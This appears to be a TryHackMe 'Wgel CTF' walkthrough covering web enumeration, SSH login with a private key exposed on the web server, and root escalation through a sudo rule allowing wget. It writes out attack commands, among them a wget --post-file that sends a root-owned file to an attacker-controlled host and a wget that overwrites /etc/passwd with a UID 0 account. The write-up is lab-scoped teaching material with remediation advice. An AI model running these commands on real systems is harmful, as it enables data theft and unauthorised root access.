# Wgel CTF — TryHackMe Walkthrough

A walkthrough of the **Wgel CTF** room on TryHackMe, covering network reconnaissance, web-source inspection, directory enumeration, SSH key discovery, and Linux privilege escalation through an overly permissive `sudo` rule for `wget`.

The web application exposes a clue to the username `jessie`. Further enumeration identifies the `/sitemap/.ssh/` directory, where an SSH private key is accessible. The key is used to authenticate to the target as `jessie`. After retrieving the user flag, sudo enumeration reveals that `jessie` can execute `wget` as root. The report demonstrates two ways this permission can be abused: reading a root-owned file by sending it to an attacker-controlled listener, and modifying `/etc/passwd` to add a new account with root privileges.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Test only systems you own or have explicit permission to assess. Target addresses, usernames, SSH keys, passwords, and flags are lab-specific. Do not reuse lab credentials or private keys elsewhere.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Wgel CTF |
| Difficulty | Easy |
| Operating System | Ubuntu Linux |
| Machine Type | Boot2Root |
| Primary Services | SSH (22), HTTP (80) |
| Web Server | Apache 2.4.18 (Ubuntu) |
| Initial Information Disclosure | Username in web-page source |
| Initial Access | Exposed SSH private key |
| Initial User | `jessie` |
| Privilege Escalation | Sudo permission to run `wget` |
| Final Access | Root |

## Scope

The assessment covers the exposed SSH and HTTP services, web-page source inspection, web directory enumeration, the `/sitemap/.ssh/` path, SSH authentication using the exposed private key, and local privilege escalation through the `jessie` account's sudo permission for `wget`. Post-exploitation testing includes reading root-owned files through an outbound HTTP request and demonstrating privileged file modification by replacing `/etc/passwd`.

## Objectives

- Enumerate exposed ports and identify service versions.
- Inspect the default Apache page source for usernames and other clues.
- Enumerate web directories with Gobuster.
- Run Nikto to identify additional web-server paths and configuration issues.
- Locate the exposed SSH private key under `/sitemap/.ssh/`.
- Set appropriate permissions on the private key and authenticate as `jessie`.
- Retrieve the user flag.
- Inspect sudo permissions and identify the unrestricted `wget` rule.
- Use `wget` to transfer a root-owned file to an attacker-controlled listener.
- Demonstrate privileged file-write access by replacing `/etc/passwd`.
- Create a password hash with OpenSSL and add a root-privileged user entry.
- Authenticate as the newly created account and verify root access.

## Skills & Tools

`Nmap` · `Gobuster` · `Nikto` · `Web Source Inspection` · `SSH` · `SSH Key Authentication` · `sudo` · `wget` · `Netcat` · `Python HTTP Server` · `OpenSSL` · `Linux Privilege Escalation`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Inspect Apache page source
        |
        v
Discover username: jessie
        |
        v
Gobuster / Nikto enumeration
        |
        v
Find /sitemap/.ssh/id_rsa
        |
        v
SSH authentication as jessie
        |
        v
Retrieve user flag
        |
        v
sudo -l identifies root wget permission
        |
        +-------------------------------+
        |                               |
        v                               v
Read root-owned file              Modify /etc/passwd
using wget POST                  using wget output option
        |                               |
        v                               v
Exfiltrate root flag              Add root-privileged user
        |                               |
        +---------------+---------------+
                        |
                        v
                  Verify root access
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service-version detection:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The report identifies SSH on port `22` and HTTP on port `80`. The web service is Apache `2.4.18` on Ubuntu. HTTP is the first service to investigate because the default page may contain source comments or other information that is not visible in the rendered page.

![Wgel CTF walkthrough evidence 01](assets/wgelctf-stage-01.png)

### 2. Inspect the Web Page Source

Open the target's HTTP page and inspect its HTML source rather than relying only on the visible page:

```text
http://<TARGET_IP>/
```

The report finds a username clue in the page source: `jessie`. Record this username for later authentication testing. Source comments and unused HTML elements can disclose useful information even when the page itself appears to be a default Apache landing page.

![Wgel CTF walkthrough evidence 02](assets/wgelctf-stage-02.png)

### 3. Web Directory Enumeration with Gobuster

Enumerate the web root:

```bash
gobuster dir -u http://<TARGET_IP>/ \
  -w <WORDLIST_PATH>
```

The report identifies the `/sitemap/` directory. This directory is worth inspecting because it may contain files or paths that are not linked from the landing page.

![Wgel CTF walkthrough evidence 03](assets/wgelctf-stage-03.png)

### 4. Additional Web Enumeration with Nikto

Run Nikto against the HTTP service to check for common web-server configuration issues and interesting paths:

```bash
nikto -h http://<TARGET_IP>/
```

The report's Nikto output provides another lead toward the `/sitemap/` content and its hidden SSH-related directory.

![Wgel CTF walkthrough evidence 04](assets/wgelctf-stage-04.png)

### 5. Initial Access — Retrieve the SSH Private Key

Browse to the discovered SSH directory:

```text
http://<TARGET_IP>/sitemap/.ssh/
```

The report shows that the `id_rsa` private-key file is accessible through the web server. Retrieve the key to the attacking machine and restrict its local permissions:

```bash
wget http://<TARGET_IP>/sitemap/.ssh/id_rsa -O id_rsa
chmod 600 id_rsa
```

The exposed private key, combined with the previously discovered username, provides a path to SSH authentication.

![Wgel CTF walkthrough evidence 05](assets/wgelctf-stage-05.png)

### 6. Authenticate as `jessie`

Connect to SSH using the recovered private key:

```bash
ssh -i id_rsa jessie@<TARGET_IP>
```

After login, confirm the current account and inspect the home directory:

```bash
whoami
pwd
ls -la
```

The report confirms a successful SSH session as `jessie`.

![Wgel CTF walkthrough evidence 06](assets/wgelctf-stage-06.png)

### 7. Retrieve the User Flag

Locate the user flag in the `jessie` home directory:

```bash
find /home -type f -name 'user_flag.txt' 2>/dev/null
```

Read the flag from the path identified in the lab:

```bash
cat /home/jessie/user_flag.txt
```

The report shows the user flag being retrieved. The flag value is intentionally omitted from this public write-up.

### 8. Inspect Sudo Permissions

Check which commands the current user can execute with elevated privileges:

```bash
sudo -l
```

The report identifies a sudo rule that allows `jessie` to run `wget` as root. Since `wget` can retrieve remote content and write it to a specified local path, this permission can provide more than simple network access: it can be abused to read or overwrite files that would otherwise be restricted.

![Wgel CTF walkthrough evidence 07](assets/wgelctf-stage-07.png)

## Privilege Escalation

### 9. Method One — Exfiltrate a Root-Owned File with `wget`

The first method in the report uses `wget` to send the contents of a root-owned file to an attacker-controlled HTTP listener. Start a listener on the attacking machine:

```bash
nc -lvnp 9000
```

Then, from the target, use the sudo-authorized `wget` command to POST the root flag to the listener:

```bash
sudo wget --post-file=/root/root_flag.txt http://<ATTACKER_IP>:9000/
```

The listener receives the HTTP request body, allowing the file contents to be read without opening the file directly in the target shell. Use only an attacker-controlled listener within the authorized lab environment.

![Wgel CTF walkthrough evidence 08](assets/wgelctf-stage-08.png)

The report shows the `wget` command executing with sudo and making the outbound request:

![Wgel CTF walkthrough evidence 09](assets/wgelctf-stage-09.png)

The listener captures the submitted content. This demonstrates that unrestricted root execution of a file-transfer utility can expose sensitive local files.

![Wgel CTF walkthrough evidence 10](assets/wgelctf-stage-10.png)

### 10. Method Two — Abuse `wget` to Modify `/etc/passwd`

The report also demonstrates a route to a root shell by using the sudo-authorized `wget` to overwrite `/etc/passwd` with a crafted version.

First, retrieve the current passwd file through the same outbound-transfer technique, then create a modified copy on the attacking machine. The report uses OpenSSL to generate a password hash for a new account:

```bash
openssl passwd -1 -salt ignite <CHOSEN_PASSWORD>
```

Use the generated hash in a new `/etc/passwd` entry with UID and GID `0`, for example:

```text
usertest:<GENERATED_HASH>:0:0:root:/root:/bin/bash
```

Do not use the example password or hash from a lab screenshot on any real system. The entry is shown to explain the security impact: a user record with UID `0` receives root identity.

![Wgel CTF walkthrough evidence 11](assets/wgelctf-stage-11.png)

The report first obtains the existing `/etc/passwd` file so that the new entry can be added without removing the original system accounts.

![Wgel CTF walkthrough evidence 12](assets/wgelctf-stage-12.png)

Generate the password hash with OpenSSL:

![Wgel CTF walkthrough evidence 13](assets/wgelctf-stage-13.png)

Add the new root-privileged account line to the downloaded passwd file. Preserve the existing entries and ensure the new line is correctly formatted.

![Wgel CTF walkthrough evidence 14](assets/wgelctf-stage-14.png)

### 11. Serve the Modified Passwd File

On the attacking machine, start a temporary HTTP server from the directory containing the modified `passwd` file:

```bash
python3 -m http.server 8000
```

From the target, use the sudo-authorized `wget` binary to download the modified file directly over `/etc/passwd`:

```bash
sudo wget http://<ATTACKER_IP>:8000/passwd -O /etc/passwd
```

This demonstrates arbitrary privileged file write through the allowed `wget` command. The original report shows the transfer and the modified account entry.

![Wgel CTF walkthrough evidence 15](assets/wgelctf-stage-15.png)

### 12. Verify the New Account and Root Access

Check that the new account is present:

```bash
getent passwd usertest
```

Switch to the newly created account:

```bash
su usertest
```

Verify the effective identity:

```bash
whoami
id
```

Because the account was created with UID `0`, the session has root privileges. The final screenshot confirms the `root` identity.

![Wgel CTF walkthrough evidence 16](assets/wgelctf-stage-16.png)

The final verification shows the successful switch to the root-privileged account:

![Wgel CTF walkthrough evidence 17](assets/wgelctf-stage-17.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Username disclosed in public web-page source | Low | Provides a valid account name for further enumeration |
| SSH private key exposed under the web root | Critical | Allows an attacker to authenticate as the associated user |
| `jessie` can execute `wget` as root | Critical | Allows privileged file reads and arbitrary file writes |
| Root-owned files can be exfiltrated using `wget --post-file` | High | Exposes sensitive data such as root flags and potentially configuration files |
| `/etc/passwd` can be overwritten by root-authorized `wget` | Critical | Allows an attacker to create a UID 0 account and obtain root access |

## Remediation Recommendations

- Never store private SSH keys inside a web-accessible directory.
- Remove sensitive files from the document root and review web-server access controls.
- Rotate any SSH keys that may have been exposed and review authentication logs for misuse.
- Disable directory listing and prevent access to hidden or sensitive paths.
- Avoid revealing usernames, internal paths, or operational details in public page source.
- Review sudo rules and do not grant unrestricted root execution of file-transfer utilities such as `wget`.
- If `wget` is required for administrative automation, restrict it to a tightly controlled wrapper with fixed URLs and destinations.
- Prevent privileged utilities from writing to sensitive system files such as `/etc/passwd`, `/etc/shadow`, and sudoers configuration.
- Monitor changes to account databases and alert on new UID 0 entries.
- Apply least privilege to all service accounts and regularly audit sudo configuration.

## References

- [TryHackMe — Wgel CTF](https://tryhackme.com/room/wgelctf)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [Nikto](https://github.com/sullo/nikto)
- [GNU Wget Manual](https://www.gnu.org/software/wget/manual/wget.html)
- [OpenSSL Documentation](https://docs.openssl.org/)
- [Wget Privilege Escalation — vk9-sec](https://vk9-sec.com/wget-privilege-escalation/)
- [Linux for Pentester: Wget Privilege Escalation](https://www.hackingarticles.in/linux-for-pentester-wget-privilege-escalation/)

---

*All 17 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX order: Nmap scan, username clue in web-page source, Gobuster results, Nikto scan, exposed SSH private-key directory, SSH login as `jessie`, sudo permission discovery, Netcat listener, root-flag POST request, captured request content, `/etc/passwd` transfer, received passwd file, OpenSSL password-hash generation, modified passwd content, modified file download, account/root verification, and final root identity. Commands are copyable; target and attacker addresses use placeholders, and credentials and flags are omitted.*
